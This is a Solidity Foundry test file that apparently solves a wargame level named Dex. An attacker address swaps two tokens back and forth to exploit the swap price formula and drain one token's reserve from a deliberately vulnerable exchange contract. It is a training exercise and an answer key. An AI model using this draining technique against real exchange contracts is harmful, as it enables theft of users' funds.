//SPDX-License-Identifier:MIT
pragma solidity ^0.8.0;

import "forge-std/Test.sol";
import "../../src/levels/Level22_Dex.sol";

contract Level22Test is Test {
    Dex public dex;
    SwappableToken public token_1;
    SwappableToken public token_2;
    address attacker = makeAddr("attacker");

    function setUp() public {
        dex = new Dex();
        token_1 = new SwappableToken(address(dex), "token_1", "T1", 110);
        token_2 = new SwappableToken(address(dex), "token_2", "T2", 110);
        dex.setTokens(address(token_1), address(token_2));
        token_1.approve(address(this), address(dex), 100);
        token_2.approve(address(this), address(dex), 100);
        dex.addLiquidity(address(token_1), 100);
        dex.addLiquidity(address(token_2), 100);
        token_1.transfer(attacker, 10);
        token_2.transfer(attacker, 10);
        vm.startPrank(attacker);
        token_1.approve(attacker, address(dex), type(uint256).max);
        token_2.approve(attacker, address(dex), type(uint256).max);
        vm.stopPrank();
    }

    function test_Exploit() public {
        vm.startPrank(attacker);

        address a = address(token_1);
        address b = address(token_2);

        while (true) {
            uint256 swapAmount = dex.balanceOf(a, attacker);
            uint256 dexBalance = dex.balanceOf(b, address(dex));

            // cap swap amount so we don't exceed dex balance
            if (dex.getSwapPrice(a, b, swapAmount) > dexBalance) {
                // calculate exact amount to drain dex completely
                swapAmount = dexBalance * dex.balanceOf(a, address(dex)) / dex.balanceOf(b, address(dex));
            }

            dex.swap(a, b, swapAmount);

            // check if dex is drained
            if (dex.balanceOf(b, address(dex)) == 0) break;

            // swap direction
            address c = a;
            a = b;
            b = c;
        }

        vm.stopPrank();

        assertTrue(
            dex.balanceOf(address(token_1), address(dex)) == 0 || dex.balanceOf(address(token_2), address(dex)) == 0,
            "Not drained!"
        );
    }
}
